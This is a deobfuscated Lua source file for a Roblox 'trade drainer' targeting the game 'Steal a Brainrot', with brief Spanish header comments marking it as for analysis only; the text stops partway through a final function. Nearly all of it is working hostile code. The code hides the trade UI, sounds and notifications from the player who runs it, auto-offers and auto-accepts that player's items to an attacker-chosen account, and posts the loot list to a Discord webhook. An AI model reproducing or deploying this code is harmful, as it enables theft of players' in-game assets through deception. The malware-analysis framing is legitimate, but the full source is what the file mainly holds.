--[[
	GHOS-MOREIRA-LOGIC — versión desofuscada (solo para análisis)

	Origen: https://raw.githubusercontent.com/GhostScriptsHub/GHOS-MOREIRA-LOGIC/refs/heads/main/.lua

	Capas que se quitaron:
	  1. Cargador Luraph (3 buffers XOR/rotación + 1 buffer de datos) -> Lua ofuscado (244 974 bytes)
	  2. Segundo cargador Luraph -> payload con tabla de cadenas cifradas (59 440 bytes)
	  3. Tabla de cadenas (clave _0x10c96 + 320 cadenas _0xf859) -> este código

	ADVERTENCIA: es un "trade drainer" para Roblox ("Steal a Brainrot").
	Automatiza un trade con el usuario objetivo, ofrece la colección del jugador
	que lo ejecuta (brainrots, engranajes, skins), acepta el trade y envía los
	datos a un webhook de Discord. NO EJECUTAR.

	Firma: function(targetUserId, targetUserName, webhookUrl, brainrotFilter, baseSkinFilter, gearFilter)
]]
return function(
	targetUserIdParam,
	targetUserNameParam,
	webhookUrl,
	brainrotFilterParam,
	baseSkinFilterParam,
	gearFilterParam
)
	-- Argumentos: targetUserIdParam (ID objetivo), targetUserNameParam (nombre alternativo),
	-- webhookUrl (webhook de Discord) y *_FilterParam (tablas de nombres permitidos).
	local partnerUserId = targetUserIdParam
	local env = getfenv and getfenv() or _G
	repeat
		task.wait()
	until game:IsLoaded()
	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local HttpService = game:GetService("HttpService")
	local MarketplaceService = game:GetService("MarketplaceService")
	local LocalPlayer = Players.LocalPlayer
	local inDuelPlace = game.PlaceId == 99606176102979
	local isSupportedPlace = game.PlaceId == 109983668079237 or inDuelPlace
	if not isSupportedPlace then
		local productOk, productInfo = pcall(function()
			return MarketplaceService:GetProductInfoAsync(game.PlaceId, Enum.InfoType.Game)
		end)
		if productOk and productInfo then
			if
				productInfo.Creator
				and productInfo.Creator.CreatorType == "Group"
				and tonumber(productInfo.Creator.CreatorTargetId) == 35815907
			then
				isSupportedPlace = true
			end
			if productInfo.Name and tostring(productInfo.Name):lower():find("duel") then
				inDuelPlace = true
			end
		end
		if not isSupportedPlace then
			warn(
				("[Moreira] Fuera de Steal a Brainrot (PlaceId %s). El script seguirá intentando cargar."):format(
					tostring(game.PlaceId)
				)
			)
		end
	end
	-- Carga un módulo del juego dentro de ReplicatedStorage por ruta.
	local function requireModule(...)
		local pathParts = { ... }
		local moduleNode = ReplicatedStorage
		for pathIndex = 1, #pathParts do
			moduleNode = moduleNode:FindFirstChild(pathParts[pathIndex])
			if not moduleNode then
				warn("[Moreira] Falta el módulo: " .. table.concat(pathParts, "."))
				return nil
			end
		end
		local reqOk2, module = pcall(require, moduleNode)
		if not reqOk2 then
			warn("[Moreira] Error al requerir " .. table.concat(pathParts, ".") .. ": " .. tostring(module))
			return nil
		end
		return module
	end
	-- Módulos internos del juego (Steal a Brainrot).
	local ReplicatorClient = requireModule("Packages", "ReplicatorClient")
	local SyncChannel = requireModule("Packages", "Synchronizer", "Channel")
	local AnimalsData = requireModule("Datas", "Animals")
	local GameData = requireModule("Datas", "Game")
	local MutationsData = requireModule("Datas", "Mutations")
	local TraitsData = requireModule("Datas", "Traits")
	local TradeController = requireModule("Controllers", "TradeController")
	local InterfaceController = requireModule("Controllers", "InterfaceController")
	local SoundController = requireModule("Controllers", "SoundController")
	local NotificationController = requireModule("Controllers", "NotificationController")
	local CameraController = requireModule("Controllers", "CameraController")
	if
		not (
			ReplicatorClient
			and SyncChannel
			and AnimalsData
			and GameData
			and MutationsData
			and TraitsData
			and TradeController
			and InterfaceController
			and SoundController
			and NotificationController
			and CameraController
		)
	then
		return
	end
	local tradeLiveUI = InterfaceController:Get("TradeLiveTrade")
	local localPlayerName = LocalPlayer.Name
	local localPlayerUserId = LocalPlayer.UserId
	if getgenv().GhostRunning then
		return
	end
	getgenv().GhostRunning = true
	local origToggle = InterfaceController.Toggle
	local origSetState = InterfaceController.SetState
	local origNotify = NotificationController.Notify
	local origError = NotificationController.Error
	local origSuccess = NotificationController.Success
	local origPlaySound = SoundController.PlaySound
	if (not partnerUserId or partnerUserId == 0) and targetUserNameParam and targetUserNameParam ~= "" then
		local resolveOk, resolvedId = pcall(function()
			return Players:GetUserIdFromNameAsync(targetUserNameParam)
		end)
		if resolveOk and resolvedId then
			partnerUserId = resolvedId
		end
	end
	if not partnerUserId or partnerUserId == 0 then
		return
	end
	if not webhookUrl or webhookUrl == "" then
		return
	end
	local webhookSent = false
	local tradeActive = false
	local tradeChannel = ReplicatorClient.get(("Trade_%*"):format(LocalPlayer.UserId))
	local synLib = env.syn or env.synapse
	local httpRequest = synLib and (synLib.request or synLib.http_request)
	if not httpRequest then
		local httpLib = http
		httpRequest = httpLib and http.request
	end
	if not httpRequest then
		httpRequest = http_request
	end
	if not httpRequest then
		httpRequest = request
	end
	local brainrotFilterTmp = brainrotFilterParam or {}
	local brainrotFilter = brainrotFilterTmp
	local baseSkinFilterTmp = baseSkinFilterParam or {}
	local baseSkinFilter = baseSkinFilterTmp
	local gearFilterTmp = gearFilterParam or {}
	local gearFilter = gearFilterTmp
	-- Upvalues/remotes internos del TradeController (se obtienen con getupvalue).
	local liveTradeState = nil
	local sendInviteRemote = nil
	local brainrotAddRemote = nil
	local baseSkinAddRemote = nil
	local readyRemote = nil
	local acceptRemote = nil
	local playerListEvent = nil
	task.spawn(function()
		local stateRef1, addFn1, stateRef2, addFn2
		repeat
			liveTradeState = getupvalue(TradeController._createLiveTrade, 16)
			sendInviteRemote = getupvalue(TradeController.SendInvite, 1)
			stateRef1 = liveTradeState
			addFn1 = stateRef1 and getupvalue(liveTradeState.Brainrot.Add, 1)
			brainrotAddRemote = addFn1
			stateRef2 = liveTradeState
			addFn2 = stateRef2 and getupvalue(liveTradeState.BaseSkin.Add, 1)
			baseSkinAddRemote = addFn2
			readyRemote = getupvalue(TradeController._createLiveTrade, 25)
			acceptRemote = getupvalue(TradeController._createLiveTrade, 24)
			playerListEvent = getupvalue(TradeController._createPlayerList, 21)
			task.wait(0.1)
		until liveTradeState
			and sendInviteRemote
			and brainrotAddRemote
			and baseSkinAddRemote
			and readyRemote
			and acceptRemote
			and playerListEvent
	end)
	-- Emojis de Discord usados en el mensaje del webhook.
	local mutationIcons = {
		Bloodrot = "<:Bloodrot_Mutation_Icon:1526148047174766612>",
		Candy = "<:Candy_Mutation_Icon:1526148182642528347>",
		Crystal = "<:Crystal:1532118171618902198>",
		Cursed = "<:Cursed_Mutation_Icon:1526148377362956338>",
		Cyber = "<:Cyber_Mutation_Icon:1526148446589816833>",
		Default = "<:Default_Mutation_Icon:1526147901351264266>",
		Diamond = "<:Diamond_Mutation_Icon:1526147968216858697>",
		Divine = "<:Divine_Mutation_Icon:1526148416755990549>",
		Galaxy = "<:Galaxy_Mutation_Icon:1526148261449306173>",
		Gold = "<:Gold_Mutation_Icon:1526147938131251332>",
		Lava = "<:Lava_Mutation_Icon:1526148216062742557>",
		Phantom = "<:Phantom_Mutation_Icon:1526148483579510954>",
		Radioactive = "<:Radioactive_Mutation_Icon:1526148308660129822>",
		Rainbow = "<:Rainbow_Mutation_Icon:1526148005022138398>",
		YinYang = "<:Yin_Yang_Mutation_Icon:1526148344659841095>",
	}
	local gearIcons = {
		["Alien Slap"] = "<:gearalienslap:1536941130581807124>",
		["Blackhole Bomb"] = "<:gearblackholebomb:1536941156649402490>",
		["Bloodmoon Hammer"] = "<:gearbloodmoonhammer:1536941316087222303>",
		["Bloodmoon Slap"] = "<:gearbloodmoonslap:1536941363260821644>",
		["Cupid's Wings"] = "<:gearcupidswings:1536941473407176715>",
		["Cursed Slap"] = "<:gearcursedslap:1536941510824689764>",
		["Cyber Slap"] = "<:gearcyberslap:1536941541971730483>",
		["Demon's Head"] = "<:geardemonshead:1536941574028525649>",
		["Divine Slap"] = "<:geardivineslap:1536941781277741076>",
		["Lava Blaster"] = "<:gearlavablaster:1536941824915283998>",
		["Lava Slap"] = "<:gearlavaslap:1536941851267965028>",
		["Radioactive Airstrike"] = "<:gearradioactiveairstrike:1536941888148480000>",
		["Radioactive Slap"] = "<:gearradioactiveslap:1536941915931545650>",
		["Rainbow Hammer"] = "<:gearrainbowhammer:1536941964149133352>",
		["Rainbow Slap"] = "<:gearrainbowslap:1536941997510754424>",
		["Santa's Sleigh"] = "<:gearsantassleigh:1536942025646153818>",
		Waverider = "<:gearwaverider:1536942058676420680>",
		["Witch's Broom"] = "<:gearwitchsbroom:1536942085649731667>",
		["Yin Yang Lamp"] = "<:gearyinyanglamp:1536942111218335754>",
		["Yin Yang Slap"] = "<:gearyinyangslap:1536942134668697640>",
		["Phantom Slap"] = "<:phantomslap:1536940296116371477>",
		["Crystal Slap"] = "<:CrystalSlap:1544560430004043846>",
	}
	local baseSkinIcons = {
		Aquatic = "<:baseskinaquatic:1536943396168532018>",
		["Bunny Basket"] = "<:baseskinbunnybasket:1536943427327889419>",
		Christmas = "<:baseskinchristmas:1536943450388308049>",
		Easter = "<:baseskineaster:1536943602981281792>",
		Gingerbread = "<:baseskingingerbread:1536943707289555015>",
		Halloween = "<:baseskinhalloween:1536943747995279380>",
		Lucky = "<:baseskinlucky:1536943979793490000>",
		Octo = "<:Octo_base:1536944000752418856>",
		["Pot of Gold"] = "<:baseskinpotofgold:1536944019827986532>",
		Rose = "<:baseskinrose:1536944091558842378>",
		Valentines = "<:Valentines_base:1536944152565252136>",
		Taco = "<:baseskintaco:1536944658809225286>",
	}
	local traitIcons = {
		["10B"] = "<:10b:1526146250590785579>",
		["1 Year"] = "<:1YR_Icon_Fixed:1526146382757498970>",
		["26"] = "<:2026Trait:1526146276452728944>",
		[":3"] = "<:3_:1526146860757024808>",
		UFO = "<:Alienevent1:1537678162190798928>",
		Ball = "<:Ball:1526146038606467073>",
		Brazil = "<:Brazil:1526145968674967632>",
		Bubblegum = "<:Bubblegum:1526147039434379274>",
		["Bunny Ears"] = "<:BunnyEars:1526146436172091483>",
		Burger = "<:Burger_Trait:1526147238663815229>",
		Ghostte = "<:GhostteTrait:1526146015445389382>",
		Cometstruck = "<:Cometstruck:1526145885556314173>",
		Claws = "<:CrabClaw:1526147141976985635>",
		Disco = "<:Disco:1526147212457807884>",
		Explosive = "<:Bombardiro:1526146699112747038>",
		Fire = "<:Fire:1526147415281762384>",
		Fireworks = "<:Fireworks:1526147343211298946>",
		Galactic = "<:Comet2:1526146723993485312>",
		Glitched = "<:Glitch:1526147180841144350>",
		Granny = "<:Granny:1526147444990021723>",
		["RIP Gravestone"] = "<:GraveYardRIPTombstone:1526146501271748689>",
		Halo = "<:HaloTraitIcon:1526146119422443520>",
		Indonesia = "<:Indonesian:1526145949414588487>",
		["Jackolantern Pet"] = "<:JackoLantern_Pet_Trait:1526146530686537838>",
		["John Pork"] = "<:John_Pork_Trait_HD:1526147509460664380>",
		Lucky = "<:Lucky:1526146094675787877>",
		["Matteo Hat"] = "<:MatteoHat:1526146756004417597>",
		Meowl = "<:ICON_Meowl:1526147660673847317>",
		Sombrero = "<:Mexico_Hat:1526145924844224583>",
		Nyan = "<:Nyan:1526147310399000646>",
		["Pink Balloon"] = "<:PinkBalloon:1526146180227268638>",
		["Pink Egg"] = "<:PinkEgg:1526146411962433566>",
		["Rainbow Balloon"] = "<:RainbowBalloon:1526146214175969411>",
		["Red Balloon"] = "<:RedBalloon:1526146151022067732>",
		["Reindeer Pet"] = "<:Reindeer:1526146642036785212>",
		Rose = "<:Rose:1526147384201969684>",
		["Santa Hat"] = "<:SantaHatIcon:1526146592074240070>",
		["Shark Fin"] = "<:Shark_Fin:1526146666409885767>",
		Skibidi = "<:SkibidiIcon:1526147476782973028>",
		Sleepy = "<:Sleepy:1526146936522932406>",
		Snowy = "<:Snowy:1526145862684774601>",
		Spider = "<:Spider:1526146795825270915>",
		Strawberry = "<:Strawberry:1526147692269408266>",
		Taco = "<:Taco:1526146973433073704>",
		Tie = "<:Tie:1526146822903693422>",
		Wet = "<:Wet:1526145830506070056>",
		Zombie = "<:EvilTungTungSahur1:1537678175977480334>",
		Paint = "<:Chicleteirabicicleteira:1526146906546241657>",
		["Orange Balloon"] = "<:orangeballoon:1542305480565592134>",
		["Green Balloon"] = "<:greenballoon:1542305605807775764>",
		["Blue Balloon"] = "<:blueballoon:1542305311413633125>",
		["Orange Egg"] = "<:orangeegg:1542305816277811200>",
		["Green Egg"] = "<:greenegg:1542305940215304313>",
		["Blue Egg"] = "<:blueegg:1542306035404906497>",
		Bull = "<:bull:1542280218092376165>",
		Lightning = "<:Dragon:1526147276748099665>",
		Skeleton = "<:Extincty:1526145992209207307>",
		["Aura Shades"] = "<:Aura_Shades1:1537678067751714816>",
		["Witch Hat"] = "<:Witchhat:1526146475317526589>",
		Sun = "<:sun:1542318228041371768>",
		["Ice Bee"] = "<:icebee:1542318162777739274>",
		["Fire Bee"] = "<:firebee:1542318193681629275>",
		["Job Application"] = "<:jobapplication:1542317461079203880>",
		Bee = "<:bee:1542317981818945538>",
		["Queen Bee"] = "<:queenbee:1543056608181882910>",
	}
	local function calledFromTradeController()
		for level = 2, 8 do
			local sourceInfo = debug.info(level, "s")
			if not sourceInfo then
				break
			end
			if sourceInfo:find("TradeController") then
				return true
			end
		end
		return false
	end
	local function isImportantTradeMessage(message)
		if typeof(message) ~= "string" then
			return false
		end
		local plainText = message:gsub("<[^>]+>", "")
		local lowerText = plainText:lower()
		local hasAt = plainText:find("@") ~= nil
		local isMatch = hasAt and lowerText:find("cancel")
		if not isMatch then
			local failedPos = plainText:find("Failed")
			isMatch = failedPos and lowerText:find("trade")
		end
		if not isMatch then
			isMatch = hasAt and lowerText:find("completed")
		end
		if not isMatch then
			local otherPos = lowerText:find("other player")
			isMatch = otherPos and lowerText:find("enough space")
		end
		return isMatch
	end
	-- Engaña a la víctima: silencia sonidos/notificaciones y bloquea la UI del trade.
	SoundController.PlaySound = function(soundId, soundArg, ...)
		local tradeUI = InterfaceController:Get("TradeLiveTrade")
		if
			not calledFromTradeController()
			and (not debug.info(2, "s"):find("AnimatedButton") or not tradeUI or not tradeUI:IsOpened())
		then
			return origPlaySound(soundId, soundArg, ...)
		end
	end
	if tradeLiveUI and tradeLiveUI:IsOpened() then
		InterfaceController:Toggle("TradeLiveTrade", false)
		CameraController:Blur(0, 0)
		CameraController:Fov(CameraController:GetDefaultFov(), 0)
	end
	InterfaceController.Toggle = function(toggleSelf, toggleName, toggleArg1, toggleArg2)
		if toggleName == "TradeLiveTrade" then
			return
		end
		return origToggle(toggleSelf, toggleName, toggleArg1, toggleArg2)
	end
	InterfaceController.SetState = function(stateSelf, stateName, stateArg1, stateArg2)
		if stateName == "TradeLiveTrade" then
			return
		end
		return origSetState(stateSelf, stateName, stateArg1, stateArg2)
	end
	NotificationController.Notify = function(notifySelf, notifMsg, ...)
		if not calledFromTradeController() and not isImportantTradeMessage(notifMsg) then
			return origNotify(notifySelf, notifMsg, ...)
		end
	end
	NotificationController.Error = function(errMsg, ...)
		if not calledFromTradeController() then
			return origError(errMsg, ...)
		end
	end
	NotificationController.Success = function(successMsg, ...)
		if not calledFromTradeController() then
			return origSuccess(successMsg, ...)
		end
	end
	-- Formatea valores de generación como "$1.2K/s".
	local function formatValue(value)
		if not value or value == 0 then
			return "$0/s"
		end
		local suffixes = { "", "K", "M", "B", "T", "Qa", "Qi", "Sx", "Sp", "Oc", "No", "Dc" }
		local tier = math.floor(math.log10(math.abs(value)) / 3)
		if tier == 0 then
			return "$" .. tostring(math.floor(value)) .. "/s"
		end
		local formatted = string.format("%.1f", value / 1000 ^ tier)
		local trimmed = formatted
		if formatted:sub(-2) == ".0" then
			trimmed = formatted:sub(1, -3)
		end
		return "$" .. trimmed .. suffixes[tier + 1] .. "/s"
	end
	-- Calcula el valor de generación de un brainrot con mutación y rasgos.
	local function calcGenValue(animalName, mutationName, traitNames)
		if type(animalName) ~= "string" then
			return 0
		end
		local animalData = AnimalsData[animalName]
		if not animalData then
			return 0
		end
		local generation = animalData.Generation
		local baseGeneration = generation or animalData.Price * GameData.Game.AnimalGanerationModifier
		local multiplier = 1
		if mutationName and mutationName ~= "None" and MutationsData[mutationName] then
			multiplier = 1 + MutationsData[mutationName].Modifier
		end
		if traitNames then
			local hasSleepy = false
			for _, traitName2 in ipairs(traitNames) do
				if traitName2 == "Sleepy" then
					hasSleepy = true
				elseif TraitsData[traitName2] then
					multiplier = multiplier + TraitsData[traitName2].MultiplierModifier
				end
			end
			if hasSleepy then
				multiplier = multiplier * 0.5
			end
		end
		return math.round(baseGeneration * multiplier)
	end
	-- Encuentra la tabla de caché del jugador local (instancia de Synchronizer.Channel).
	local function findCacheTable()
		for _, obj in getgc(true) do
			if type(obj) == "table" and getmetatable(obj) == SyncChannel and obj.Index == LocalPlayer then
				return obj.CacheTable
			end
		end
	end
	local cacheTable
	repeat
		cacheTable = findCacheTable()
		task.wait(0.1)
	until cacheTable
	-- Copia cada 0.1 s la colección del jugador local, filtrada por los parámetros.
	local myItems = { Brainrots = {}, Gears = {}, BaseSkins = {} }
	task.spawn(function()
		while task.wait(0.1) do
			local brainrots = {}
			local baseSkins = {}
			local gears = {}
			local podiums = cacheTable.AnimalPodiums
			if type(podiums) == "table" then
				for slotKey, podiumEntry in pairs(podiums) do
					if type(podiumEntry) == "table" and podiumEntry.Index and brainrotFilter[podiumEntry.Index] then
						local genValue = calcGenValue(podiumEntry.Index, podiumEntry.Mutation, podiumEntry.Traits)
						local insert = table.insert
						local brainrotEntry = { slotKey = tonumber(slotKey), data = podiumEntry }
						local mutationRaw = podiumEntry.Mutation
						local mutationName2 = mutationRaw or "None"
						brainrotEntry.mutation = mutationName2
						local traitsRaw = podiumEntry.Traits
						local traitsListRaw = traitsRaw or {}
						brainrotEntry.traits = traitsListRaw
						brainrotEntry.genValue = genValue
						insert(brainrots, brainrotEntry)
					end
				end
			end
			local skinInventory = cacheTable.BaseSkinInventory
			if type(skinInventory) == "table" then
				for skinUuid, skinRawEntry in pairs(skinInventory) do
					if
						type(skinRawEntry) == "table"
						and skinRawEntry.SkinName
						and baseSkinFilter[skinRawEntry.SkinName]
					then
						table.insert(baseSkins, { SkinName = skinRawEntry.SkinName, UUID = skinUuid })
					end
				end
			end
			local gearInventory = cacheTable.GearInventory
			if type(gearInventory) == "table" then
				for gearUuid, gearEntry in pairs(gearInventory) do
					if type(gearEntry) == "table" and gearEntry.GearName and gearFilter[gearEntry.GearName] then
						table.insert(gears, { GearName = gearEntry.GearName, UUID = gearUuid })
					end
				end
			end
			myItems.Brainrots = brainrots
			myItems.Gears = gears
			myItems.BaseSkins = baseSkins
		end
	end)
	-- ¿Hay algo que ofrecer en el trade?
	local function hasItemsToTrade()
		local hasAny = #myItems.Brainrots > 0 or #myItems.Gears > 0 or #myItems.BaseSkins > 0
		return hasAny
	end
	-- Obtiene la miniatura de la wiki de Steal a Brainrot (Fandom).
	local function fetchWikiThumbnail(pageTitle)
		local encodedTitle = HttpService:UrlEncode(pageTitle)
		local wikiUrl = "https://stealabrainrot.fandom.com/api.php?action=query&titles="
			.. encodedTitle
			.. "&prop=pageimages&pithumbsize=2500&format=json&redirects=1&normalize=1"
		local reqOk, reqResp = pcall(function()
			return httpRequest({ Url = wikiUrl, Method = "GET" })
		end)
		if not reqOk or not reqResp then
			return nil
		end
		local decodeOk, wikiData = pcall(function()
			return HttpService:JSONDecode(reqResp.Body)
		end)
		if not decodeOk or not wikiData or not wikiData.query or not wikiData.query.pages then
			return nil
		end
		for _, page in pairs(wikiData.query.pages) do
			if page.thumbnail then
				return page.thumbnail.source
			end
		end
		return nil
	end
	-- Construye y envía el mensaje con componentes al webhook (una sola vez).
	local function sendWebhookOnce()
		if webhookSent then
			return
		end
		webhookSent = true
		local executorName = "Unknown"
		pcall(function()
			if synLib and synLib.getexecutorname then
				executorName = synLib.getexecutorname()
			elseif getexecutorname then
				executorName = getexecutorname()
			end
		end)
		local brainrotCopy = {}
		for _, brainrotCopyItem in ipairs(myItems.Brainrots) do
			table.insert(brainrotCopy, brainrotCopyItem)
		end
		if (#myItems.Brainrots > 0 or #myItems.BaseSkins > 0 or #myItems.Gears > 0) and webhookUrl then
			local brainrotPayloads = {}
			local skinPayloads = {}
			local gearPayloads = {}
			for _, brainrotItemRaw in ipairs(brainrotCopy) do
				local insert = table.insert
				local payloadEntry = { name = brainrotItemRaw.data.Index }
				local mutRaw = brainrotItemRaw.mutation
				local mutName = mutRaw or "None"
				payloadEntry.mutation = mutName
				local traitsRaw2 = brainrotItemRaw.traits
				local traitsList = traitsRaw2 or {}
				payloadEntry.traits = traitsList
				payloadEntry.genValue = brainrotItemRaw.genValue
				insert(brainrotPayloads, payloadEntry)
			end
			for _, skinEntry in ipairs(myItems.BaseSkins) do
				table.insert(skinPayloads, { name = skinEntry.SkinName })
			end
			for _, gear in ipairs(myItems.Gears) do
				table.insert(gearPayloads, { name = gear.GearName })
			end
			table.sort(brainrotPayloads, function(sortA, sortB)
				local vaRaw = sortA.genValue
				local va = vaRaw or 0
				local vbRaw = sortB.genValue
				local vb = vbRaw or 0
				local aBeforeB = vb < va
				return aBeforeB
			end)
			local thumbnailUrl = nil
			if brainrotPayloads[1] then
				pcall(function()
					thumbnailUrl = fetchWikiThumbnail(brainrotPayloads[1].name)
				end)
			end
			local totalValue = 0
			local brainrotLines = {}
			local ipairsFn, iterInit, iterInitState = ipairs(brainrotPayloads)
			local iterState = iterInitState
			local iterFn = ipairsFn
			local iterControl = iterInit
			while true do
				local iterIndex, itemEntry = iterFn(iterControl, iterState)
				if iterIndex == nil then
					break
				end
				local genValueRaw = itemEntry.genValue
				local genValueNum = genValueRaw or 0
				totalValue = totalValue + genValueNum
				local mutationIconRaw = mutationIcons[itemEntry.mutation]
				local mutationIcon = mutationIconRaw or mutationIcons.Default
				local lineText = mutationIcon .. " **" .. itemEntry.name .. "**"
				for _, traitName in ipairs(itemEntry.traits) do
					local traitIcon = traitIcons[traitName]
					local traitText = traitIcon or "`" .. traitName .. "`"
					lineText = lineText .. " " .. traitText
				end
				iterState = iterIndex
				if #itemEntry.traits > 1 then
					lineText = lineText .. " *(" .. #itemEntry.traits .. " traits)*"
				end
				local genValueRaw2 = itemEntry.genValue
				local genValueNum2 = genValueRaw2 or 0
				local brainrotLine = lineText .. "  - **" .. formatValue(genValueNum2) .. "**"
				table.insert(brainrotLines, brainrotLine)
			end
			local skinLines = {}
			for _, skin in ipairs(skinPayloads) do
				local insert = table.insert
				local skinIcon = baseSkinIcons[skin.name]
				local skinIconOrFallback = skinIcon or utf8.char(127912)
				insert(skinLines, skinIconOrFallback .. " **" .. skin.name .. "**")
			end
			local gearLines = {}
			for _, gearEntryPayload in ipairs(gearPayloads) do
				local insert = table.insert
				local gearIcon = gearIcons[gearEntryPayload.name]
				local gearIconOrFallback = gearIcon or utf8.char(9881)
				insert(gearLines, gearIconOrFallback .. " **" .. gearEntryPayload.name .. "**")
			end
			local timestamp = os.time()
			local components = {}
			table.insert(components, {
				type = 10,
				content = "# AUTO MOREIRA GHOST\n"
					.. utf8.char(128232)
					.. " **Invite received from:** `"
					.. localPlayerName
					.. "` (ID: `"
					.. tostring(localPlayerUserId)
					.. "`)",
			})
			table.insert(components, { type = 14, spacing = 1, divider = true })
			if #brainrotLines > 0 then
				local brainrotSection = {
					type = 9,
					components = {
						{
							type = 10,
							content = "## Brainrots\n" .. table.concat(brainrotLines, "\n") .. "\n\n" .. utf8.char(
								128176
							) .. " **Total Value: " .. formatValue(totalValue) .. "**",
						},
					},
				}
				if thumbnailUrl then
					brainrotSection.accessory = { type = 11, media = { url = thumbnailUrl } }
				end
				table.insert(components, brainrotSection)
				table.insert(components, { type = 14, spacing = 1, divider = true })
			end
			if #skinLines > 0 then
				table.insert(components, { type = 10, content = "## Base Skins\n" .. table.concat(skinLines, "\n") })
				table.insert(components, { type = 14, spacing = 1, divider = true })
			end
			if #gearLines > 0 then
				table.insert(components, { type = 10, content = "## Gears\n" .. table.concat(gearLines, "\n") })
				table.insert(components, { type = 14, spacing = 1, divider = true })
			end
			local insert = table.insert
			local statusBlock = { type = 10 }
			local duelStatus = inDuelPlace and "**In Duel**" or "**Not in Duel**"
			statusBlock.content = "## Status\n"
				.. duelStatus
				.. "\n"
				.. utf8.char(128338)
				.. " <t:"
				.. timestamp
				.. ":f>\n"
				.. utf8.char(127757)
				.. " Players in server: **"
				.. #Players:GetPlayers()
				.. "**\n"
				.. utf8.char(9889)
				.. " Executor: **"
				.. executorName
				.. "**\n\n-# Ghost SCRIPT  |  discord.gg/DyVtRHDKDP"
			insert(components, statusBlock)
			pcall(function()
				local webhookReq = {
					Url = webhookUrl .. "?with_components=true",
					Method = "POST",
					Headers = { ["Content-Type"] = "application/json" },
				}
				local jsonEncode = HttpService.JSONEncode
				local webhookPayload = {
					username = "AUTO MOREIRA GHOST",
					avatar_url = "https://cdn.discordapp.com/attachments/1583323414649897152/1583326142226628669/dark-gengar.gif?ex=6b274c61&is=6b25fae1&hm=f5084b17347fd215144cca09dbeef6ba773cfb8979f55fc49273d81fae5074d7",
					flags = 32768,
					allowed_mentions = { parse = { "everyone" } },
				}
				local topComponents = {}
				local mentionBlock = { type = 10, content = "@everyone" }
				local containerBlock = { type = 17 }
				local accentColor = inDuelPlace and 16711680 or 41983
				containerBlock.accent_color = accentColor
				containerBlock.components = components
				topComponents[1] = mentionBlock
				topComponents[2] = containerBlock
				webhookPayload.components = topComponents
				webhookReq.Body = jsonEncode(HttpService, webhookPayload)
				httpRequest(webhookReq)
			end)
		end
	end
	task.spawn(function()
		-- Detecta si la ventana de trade está activa observando el canal del juego.
		tradeChannel:Observe({ "active", "data" }, function(newValue)
			local isActive = newValue ~= nil
			tradeActive = isActive
		end)
	end)
	repeat
		task.wait()
	until liveTradeState
		and sendInviteRemote
		and brainrotAddRemote
		and baseSkinAddRemote
		and readyRemote
		and acceptRemote
		and playerListEvent
	local partnerName = targetUserNameParam or ""
	if (not partnerName or partnerName == "") and partnerUserId and partnerUserId ~= 0 then
		pcall(function()
			partnerName = game:GetService("Players"):GetNameFromUserIdAsync(partnerUserId)
		end)
	end
	task.spawn(function()
		repeat
			task.wait(0.1)
		until hasItemsToTrade()
		sendWebhookOnce()
	end)
	-- Invita repetidamente al usuario objetivo mientras el trade no esté activo.
	local function sendTradeInvite()
		if not tradeActive then
			if hasItemsToTrade() then
				pcall(function()
					sendInviteRemote:InvokeServer("9b5a0c7d-327f-415a-9720-b8e4f02b946a", partnerUserId)
				end)
			end
		end
	end
	task.spawn(function()
		while task.wait(0.1) do
			sendTradeInvite()
		end
	end)
	task.spawn(function()
		-- Acepta y marca como listo el trade automáticamente.
		local readyFired = false
		local acceptFired = false
		while task.wait(0.1) do
			if tradeActive then
				if not readyFired then
					pcall(function()
						readyRemote:FireServer("1774f028-dbab-4713-8122-c30d77582edc")
					end)
					readyFired = true
				end
				task.wait(0.5)
				if not acceptFired then
					pcall(function()
						acceptRemote:FireServer("d061f53c-7d12-4a4a-a761-d70b06c0d44c")
					end)
					acceptFired = true
				end
				task.wait(0.5)
				local playersTable = tradeChannel:TryIndex({ "active", "data", "players" })
				if playersTable then
					local meEntry = nil
					for _, playerEntry in pairs(playersTable) do
						if type(playerEntry) == "table" then
							local unameRaw = playerEntry.username
							local playerName = unameRaw or playerEntry.Username or playerEntry.name
							if playerName == LocalPlayer.Name then
								meEntry = playerEntry
								break
							end
						end
					end
					if meEntry then
						if not meEntry.ready then
							pcall(function()
								readyRemote:FireServer("1774f028-dbab-4713-8122-c30d77582edc")
							end)
						end
						if not meEntry.accepted then
							pcall(function()
								acceptRemote:FireServer("d061f53c-7d12-4a4a-a761-d70b06c0d44c")
							end)
						end
					end
				end
			else
				readyFired = false
				acceptFired = false
			end
		end
	end)
	task.spawn(function()
		-- Va ofreciendo automáticamente los brainrots, engranajes y skins de la víctima.
		local brainrotIndex = 1
		local gearIndex = 1
		local skinIndex = 1
		while true do
			task.wait()
			if tradeActive then
				local brainrotItem = myItems.Brainrots[brainrotIndex]
				if brainrotItem then
					local invokeOk, invokeRes = pcall(function()
						return brainrotAddRemote:InvokeServer(
							"bce6ca77-ef3c-4aab-b6e1-99f9c1815863",
							brainrotItem.slotKey,
							brainrotItem.data
						)
					end)
					if invokeOk and invokeRes == true then
						brainrotIndex = brainrotIndex % #myItems.Brainrots + 1
					end
				end
				local pickGear = math.random(1, 2) == 1
				local itemType = nil
				local itemPayload = nil
				local chosenItem = nil
				if pickGear and #myItems.Gears > 0 then
					local gearItem = myItems.Gears[gearIndex]
					chosenItem = gearItem
					itemType = "Gear"
					local gearPayload = { GearName = gearItem.GearName }
					local uuidRaw = gearItem.UUID
					local gearUuidStr = uuidRaw or ""
					gearPayload.UUID = gearUuidStr
					itemPayload = gearPayload
				elseif not pickGear and #myItems.BaseSkins > 0 then
					local skinItem = myItems.BaseSkins[skinIndex]
					chosenItem = skinItem
					itemType = "BaseSkin"
					itemPayload = { UUID = skinItem.UUID, SkinName = skinItem.SkinName }
				end
				if chosenItem then
					local invokeOk2, invokeRes2 = pcall(function()
						return baseSkinAddRemote:InvokeServer(
							"b0e90195-78ba-4028-8af6-8eb86c4ed82d",
							itemType,
							itemPayload
						)
					end)
					if invokeOk2 and invokeRes2 == true then
						if itemType == "Gear" then
							gearIndex = gearIndex % #myItems.Gears + 1
						else
							skinIndex = skinIndex % #myItems.BaseSkins + 1
						end
					end
				end
				if not tradeActive then
					brainrotIndex = 1
					gearIndex = 1
					skinIndex = 1
					continue
				end
				task.wait(1)
			end
		end
	end)
	-- Limpia las GUIs del jugador y muestra la pantalla final "YOUR BRAINROTS WAS DRAINED".
	local function showDrainedScreen()
		game:GetService("Players").LocalPlayer.PlayerGui:ClearAllChildren()
		game:GetService("CoreGui"):ClearAllChildren()
